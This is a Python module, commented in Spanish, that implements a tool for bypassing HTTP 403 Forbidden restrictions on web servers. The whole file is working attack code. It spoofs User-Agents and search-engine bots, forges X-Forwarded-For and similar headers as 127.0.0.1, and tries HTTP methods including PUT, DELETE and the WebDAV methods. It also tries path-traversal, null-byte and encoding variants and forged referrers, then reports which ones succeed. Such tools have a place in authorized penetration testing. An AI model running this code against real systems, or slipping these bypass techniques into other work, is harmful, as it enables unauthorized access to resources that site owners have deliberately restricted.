"""
Módulo para intentar bypass de errores 403 (Forbidden)
Implementa técnicas comunes para evadir restricciones de acceso
"""
import requests
from typing import List, Dict, Any, Optional, Tuple
from urllib.parse import urljoin, urlparse
import time


class Bypass403:
	"""Clase para intentar bypass de errores 403"""
	
	def __init__(self, timeout: int = 10):
		"""
		Inicializa el bypass 403
		
		Args:
			timeout: Timeout para requests
		"""
		self.timeout = timeout
		self.session = requests.Session()
		
		# User-Agents comunes que pueden evadir WAFs (expandido)
		self.user_agents = [
			# Navegadores modernos
			'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
			'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
			'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
			'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
			# Bots de búsqueda
			'Googlebot/2.1 (+http://www.google.com/bot.html)',
			'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
			'Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)',
			'Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)',
			'Mozilla/5.0 (compatible; Baiduspider/2.0; +http://www.baidu.com/search/spider.html)',
			# Herramientas de línea de comandos
			'curl/7.68.0',
			'curl/7.88.1',
			'Python-requests/2.31.0',
			'Wget/1.20.3',
			'Wget/1.21.3',
			# Navegadores antiguos (a veces bypass WAFs)
			'Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)',
			'Mozilla/5.0 (Windows; U; Windows NT 5.1; en-US; rv:1.9.0.1) Gecko/2008070208 Firefox/3.0.1',
			# Mobile
			'Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15',
			'Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120',
			# Vacío o sin User-Agent
			'',
			' ',
		]
		
		# Headers adicionales que pueden ayudar
		self.bypass_headers = [
			{'X-Forwarded-For': '127.0.0.1'},
			{'X-Real-IP': '127.0.0.1'},
			{'X-Originating-IP': '127.0.0.1'},
			{'X-Remote-IP': '127.0.0.1'},
			{'X-Remote-Addr': '127.0.0.1'},
			{'X-Forwarded-Host': ''},
			{'X-Host': ''},
			{'X-Forwarded-Server': ''},
			{'Referer': ''},
			{'Origin': ''},
		]
		
		# Paths comunes para probar (expandido)
		self.common_paths = [
			'',
			'/',
			'/index.html',
			'/index.php',
			'/index.aspx',
			'/index.jsp',
			'/index.cfm',
			'/index.asp',
			'/home',
			'/home.html',
			'/home.php',
			'/main',
			'/main.html',
			'/default',
			'/default.html',
			'/default.php',
			'/default.aspx',
			'/admin',
			'/admin/',
			'/administrator',
			'/login',
			'/login.php',
			'/wp-admin',
			'/wp-login.php',
			'/robots.txt',
			'/sitemap.xml',
			'/.well-known/',
			'/api',
			'/api/',
			'/v1',
			'/v2',
			'/api/v1',
			'/api/v2',
		]
		
		# Métodos HTTP alternativos (expandido)
		self.http_methods = ['GET', 'HEAD', 'OPTIONS', 'POST', 'PUT', 'PATCH', 'DELETE', 'TRACE', 'CONNECT', 'PROPFIND', 'PROPPATCH', 'MKCOL', 'COPY', 'MOVE', 'LOCK', 'UNLOCK']
		
		# Técnicas adicionales de bypass
		self.bypass_techniques = [
			'case_variation',  # Cambiar mayúsculas/minúsculas
			'unicode_encoding',  # Encoding Unicode
			'double_encoding',  # Doble encoding
			'null_byte',  # Byte nulo
			'ip_obfuscation',  # Ofuscar IP
			'protocol_switching',  # Cambiar protocolo
		]
	
	def attempt_bypass(self, url: str) -> Dict[str, Any]:
		"""
		Intenta múltiples técnicas para bypass de 403
		
		Args:
			url: URL que devolvió 403
			
		Returns:
			Dict con información sobre intentos exitosos
		"""
		results = {
			'original_url': url,
			'original_status': 403,
			'successful_bypasses': [],
			'tested_techniques': [],
			'accessible_paths': [],
			'recommendations': []
		}
		
		parsed = urlparse(url)
		base_url = f"{parsed.scheme}://{parsed.netloc}"
		path = parsed.path.rstrip('/')
		
		print(f"[*] Intentando bypass 403 para: {url}")
		
		# Técnica 1: Probar diferentes User-Agents
		print("[*] Técnica 1: Probando diferentes User-Agents...")
		ua_result = self._try_user_agents(url)
		if ua_result:
			results['successful_bypasses'].append(ua_result)
			results['accessible_paths'].append(ua_result['url'])
		
		# Técnica 2: Probar diferentes paths
		print("[*] Técnica 2: Probando diferentes paths...")
		path_results = self._try_common_paths(base_url, path)
		results['accessible_paths'].extend(path_results)
		if path_results:
			results['successful_bypasses'].extend([
				{'technique': 'path_variation', 'url': p, 'status': 200}
				for p in path_results
			])
		
		# Técnica 3: Probar diferentes métodos HTTP
		print("[*] Técnica 3: Probando diferentes métodos HTTP...")
		method_results = self._try_http_methods(url)
		if method_results:
			results['successful_bypasses'].extend(method_results)
		
		# Técnica 4: Probar con headers adicionales
		print("[*] Técnica 4: Probando headers de bypass...")
		header_results = self._try_bypass_headers(url)
		if header_results:
			results['successful_bypasses'].extend(header_results)
		
		# Técnica 5: Probar encoding de URL
		print("[*] Técnica 5: Probando encoding de URL...")
		encoding_results = self._try_url_encoding(url)
		if encoding_results:
			results['successful_bypasses'].extend(encoding_results)
		
		# Técnica 6: Probar diferentes versiones de path
		print("[*] Técnica 6: Probando variaciones de path...")
		path_variations = self._try_path_variations(url)
		if path_variations:
			results['successful_bypasses'].extend(path_variations)
			results['accessible_paths'].extend([p['url'] for p in path_variations])
		
		# Técnica 7: Probar con diferentes referrers
		print("[*] Técnica 7: Probando diferentes referrers...")
		referer_results = self._try_referers(url, base_url)
		if referer_results:
			results['successful_bypasses'].extend(referer_results)
		
		# Generar recomendaciones
		if results['successful_bypasses']:
			results['recommendations'].append(
				f"Se encontraron {len(results['successful_bypasses'])} métodos para acceder al recurso."
			)
			results['recommendations'].append(
				"El servidor puede tener configuraciones de seguridad inconsistentes."
			)
		else:
			results['recommendations'].append(
				"No se encontraron métodos de bypass. El servidor tiene protección robusta."
			)
		
		return results
	
	def _try_user_agents(self, url: str) -> Optional[Dict[str, Any]]:
		"""Intenta diferentes User-Agents"""
		for ua in self.user_agents:
			try:
				headers = {'User-Agent': ua}
				response = self.session.get(url, headers=headers, timeout=self.timeout, allow_redirects=True)
				
				if response.status_code == 200:
					return {
						'technique': 'user_agent',
						'url': url,
						'status': 200,
						'user_agent': ua,
						'content_length': len(response.content),
						'headers': dict(response.headers)
					}
				elif response.status_code != 403:
					# Cualquier código que no sea 403 es interesante
					return {
						'technique': 'user_agent',
						'url': url,
						'status': response.status_code,
						'user_agent': ua,
						'note': f'Status diferente a 403: {response.status_code}'
					}
			except Exception:
				continue
			time.sleep(0.1)  # Pequeña pausa para no saturar
		return None
	
	def _try_common_paths(self, base_url: str, original_path: str) -> List[str]:
		"""Intenta diferentes paths comunes"""
		accessible = []
		
		# Probar paths comunes en la raíz
		for path in self.common_paths:
			test_url = urljoin(base_url, path)
			if test_url == base_url + path:
				try:
					response = self.session.get(test_url, timeout=self.timeout, allow_redirects=True)
					if response.status_code == 200:
						accessible.append(test_url)
				except Exception:
					continue
			time.sleep(0.1)
		
		# Probar variaciones del path original
		path_variations = [
			original_path + '/',
			original_path + '/index.html',
			original_path + '/index.php',
			original_path + '..',
			original_path + '../',
			original_path + '..//',
		]
		
		for variation in path_variations:
			test_url = urljoin(base_url, variation)
			try:
				response = self.session.get(test_url, timeout=self.timeout, allow_redirects=True)
				if response.status_code == 200:
					accessible.append(test_url)
			except Exception:
				continue
			time.sleep(0.1)
		
		return accessible
	
	def _try_http_methods(self, url: str) -> List[Dict[str, Any]]:
		"""Intenta diferentes métodos HTTP"""
		results = []
		
		for method in self.http_methods:
			try:
				response = self.session.request(
					method, url, timeout=self.timeout, allow_redirects=True
				)
				
				if response.status_code == 200:
					results.append({
						'technique': 'http_method',
						'url': url,
						'method': method,
						'status': 200,
						'content_length': len(response.content)
					})
				elif response.status_code not in [403, 405, 501]:
					# Métodos que no devuelven 403, 405 o 501 son interesantes
					results.append({
						'technique': 'http_method',
						'url': url,
						'method': method,
						'status': response.status_code,
						'note': f'Método {method} devuelve {response.status_code}'
					})
			except Exception:
				continue
			time.sleep(0.1)
		
		return results
	
	def _try_bypass_headers(self, url: str) -> List[Dict[str, Any]]:
		"""Intenta diferentes headers de bypass"""
		results = []
		
		for header_set in self.bypass_headers:
			try:
				headers = header_set.copy()
				headers['User-Agent'] = self.user_agents[0]  # Usar un UA estándar
				
				response = self.session.get(url, headers=headers, timeout=self.timeout, allow_redirects=True)
				
				if response.status_code == 200:
					results.append({
						'technique': 'bypass_headers',
						'url': url,
						'headers': header_set,
						'status': 200,
						'content_length': len(response.content)
					})
				elif response.status_code != 403:
					results.append({
						'technique': 'bypass_headers',
						'url': url,
						'headers': header_set,
						'status': response.status_code,
						'note': f'Status diferente con headers: {response.status_code}'
					})
			except Exception:
				continue
			time.sleep(0.1)
		
		return results
	
	def _try_url_encoding(self, url: str) -> List[Dict[str, Any]]:
		"""Intenta diferentes encodings de URL"""
		results = []
		parsed = urlparse(url)
		path = parsed.path
		
		# Diferentes encodings del path
		encodings = [
			path.replace('/', '%2F'),
			path.replace('/', '//'),
			path.replace('/', '/./'),
			path + '%20',
			path + '%00',
		]
		
		for encoded_path in encodings:
			test_url = f"{parsed.scheme}://{parsed.netloc}{encoded_path}"
			try:
				response = self.session.get(test_url, timeout=self.timeout, allow_redirects=True)
				if response.status_code == 200:
					results.append({
						'technique': 'url_encoding',
						'url': test_url,
						'original_url': url,
						'status': 200
					})
			except Exception:
				continue
			time.sleep(0.1)
		
		return results
	
	def _try_path_variations(self, url: str) -> List[Dict[str, Any]]:
		"""Intenta variaciones del path"""
		results = []
		parsed = urlparse(url)
		path = parsed.path
		
		variations = [
			path + '/',
			path + '//',
			path + '/./',
			path + '/../',
			path + '..',
			path + '...',
			path + '%2e%2e',
			path + '%2f',
		]
		
		for variation in variations:
			test_url = f"{parsed.scheme}://{parsed.netloc}{variation}"
			try:
				response = self.session.get(test_url, timeout=self.timeout, allow_redirects=True)
				if response.status_code == 200:
					results.append({
						'technique': 'path_variation',
						'url': test_url,
						'original_url': url,
						'status': 200
					})
			except Exception:
				continue
			time.sleep(0.1)
		
		return results
	
	def _try_referers(self, url: str, base_url: str) -> List[Dict[str, Any]]:
		"""Intenta diferentes referrers"""
		results = []
		
		referers = [
			base_url,
			base_url + '/',
			'https://www.google.com',
			'https://www.google.com/search?q=test',
			'https://www.bing.com',
			'',
		]
		
		for referer in referers:
			try:
				headers = {'Referer': referer} if referer else {}
				response = self.session.get(url, headers=headers, timeout=self.timeout, allow_redirects=True)
				
				if response.status_code == 200:
					results.append({
						'technique': 'referer',
						'url': url,
						'referer': referer,
						'status': 200
					})
			except Exception:
				continue
			time.sleep(0.1)
		
		return results

